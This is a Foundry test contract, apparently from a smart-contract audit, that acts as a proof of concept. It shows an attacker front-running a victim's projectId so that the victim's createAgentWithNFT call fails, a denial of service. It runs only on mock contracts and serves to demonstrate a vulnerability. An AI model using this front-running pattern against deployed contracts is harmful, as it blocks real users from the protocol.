// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L04b1_r2 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    address thirdParty;

    function exploit() internal override {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);
        thirdParty = vm.addr(0xC0FFEE);

        nft.mint(victim, 1);
        nft.mint(victim, 2);
        nft.mint(thirdParty, 3);
        nft.mint(thirdParty, 4);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        _round(victim, keccak256("p1"), keccak256("p2"), 1, 2, "createAgentWithNFT_r1");
        _round(thirdParty, keccak256("p3"), keccak256("p4"), 3, 4, "createAgentWithNFT_r2");
    }

    function _round(
        address user,
        bytes32 pBefore,
        bytes32 pAfter,
        uint256 tokenBefore,
        uint256 tokenAfter,
        string memory label
    ) private {
        vm.prank(user);
        bool okBefore = _probe(label, address(blueprint), _agentData(pBefore, "propB", "urlB", tokenBefore));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs the victim's intended projectId, consuming it.
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pAfter, "propA", "urlA");

        vm.prank(user);
        bool okAfter = _probe(label, address(blueprint), _agentData(pAfter, "propA", "urlA", tokenAfter));
        assertFalse(okAfter, "after probe succeeded (no DoS)");
    }

    function _agentData(bytes32 projectId, string memory prop, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            prop,
            address(0),
            url,
            tokenId
        );
    }
}
